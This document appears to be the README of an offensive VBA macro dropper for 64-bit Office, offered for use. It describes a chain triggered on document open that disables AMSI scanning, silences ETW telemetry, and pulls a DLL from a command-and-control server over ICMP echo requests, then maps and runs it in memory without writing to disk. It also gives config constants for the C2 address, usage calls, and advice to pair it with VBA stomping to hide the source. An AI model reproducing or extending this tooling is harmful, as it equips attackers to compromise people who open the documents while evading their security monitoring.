# Dropper — ICMP (VBA)

The whole chain in one module, with the payload retrieved over ICMP echo
request/reply. Paste into a standard module, set the config constants at the
top, and wire `Document_Open` (see `ThisDocument.txt`). 64-bit Office.

Two variants, per repo convention:

- `Dropper_ICMP_Standalone.bas`: self-contained, paste and go
- `Dropper_ICMP.bas`: same logic, reuses `WinAPI_Core.bas` for shared declares
- Internal module names are neutral (`RunCtx` / `RunCtx_Standalone`), same
  convention as `ScanCtx` and `EvtCtx`.

## The chain

```
Document_Open
  -> stage 1: ScanCtx   runtime content-scan neutralization   (AmsiNeutralize)
  -> stage 2: EvtCtx    user-mode ETW silencing               (EtwSilence)
  -> stage 3: RefLoader ICMP fetch + manual map + DllMain     (ReflectiveLoader_ICMP)
```

Stages 1 and 2 are the same verified code as in `Dropper_WinHTTP`, inlined.
Stage 3 is the same verified transport as `ReflectiveLoader_ICMP`: a 4-byte
little-endian request (`&HFFFFFFFF` = size query, otherwise a byte offset) is
sent as echo data with `IcmpSendEcho`; a custom responder on the C2 answers
with the requested chunk in the echo reply. No file is written to disk.

Both neutralizers arm before the transport runs, so the ICMP traffic and
everything after it happens with scans redirected and user-mode telemetry
silent. Stage failures degrade rather than abort for stages 1-2; stage 3
failures abort. The report (`GetReport`) records `scan=...;etw=...;dll=...`.

## Config

```vba
Private Const SERVER_HOST As String = "127.0.0.1"   ' C2 IP (ICMP takes an address, not a name)
Private Const CHUNK_SIZE As Long = 1024             ' must match the server's chunk size
Private Const ICMP_TIMEOUT As Long = 5000
```

`CHUNK_SIZE` must match the server's chunk size (~1 KB practical max per
echo reply).

## Server-side

Same protocol as `ReflectiveLoader_ICMP`: run the responder from
`../ReflectiveLoader_ICMP/server.py` (raw socket, needs Administrator) or any
implementation that answers the size query and chunk offsets described in its
README. Unlike WinHTTP there is no port and no URL — the C2 is an IP address.

## Differences from the component modules

Same as `Dropper_WinHTTP`: no UI (`Run` returns True/False, `GetReport`
returns the state string), no disarm on document close (`DisarmAll` exists for
manual use), `DEV_LOG` for the self-test, and the `IMAGE_REL_BASED_HIGHLOW`
relocation fix over the original loader (adds in `LongPtr`, stores the low
dword — the original `CLng(delta And &HFFFFFFFF)` overflows in VBA when the
relocation delta has bit 31 set).

One addition over the loader: the DNS-equivalent of hostile-input hardening —
`DownloadPayload` is fully quiet (no `Debug.Print`, no `MsgBox`) and returns an
empty array on any transport failure; `Run` reports `dll=fetch-failed`.

## Limitations

Inherited from both components; see their READMEs. The short list: 64-bit
Office only; the ETW gate offsets are ntdll-build facts (rerun the functional
test per build); registrations created after arming are not silenced;
kernel-side telemetry (ETW-TI, callbacks, the minifilter) is untouched and
belongs to the payload. ICMP specifics: high ping volume may be flagged, and
the responder needs a raw socket (root/admin on the C2). The client side
(`IcmpSendEcho`) needs no elevation.

## Usage

```vba
RunCtx_Standalone.Run        ' full chain; True when the DLL mapped and ran
RunCtx_Standalone.GetReport  ' scan=redirected;etw=silenced;dll=<hex base>
RunCtx_Standalone.DisarmAll  ' restore both neutralizers (payload stays mapped)
```

Pair with `vba-stomp` on the carrier document: the stomp kills the on-disk
source, the chain kills the runtime surfaces.
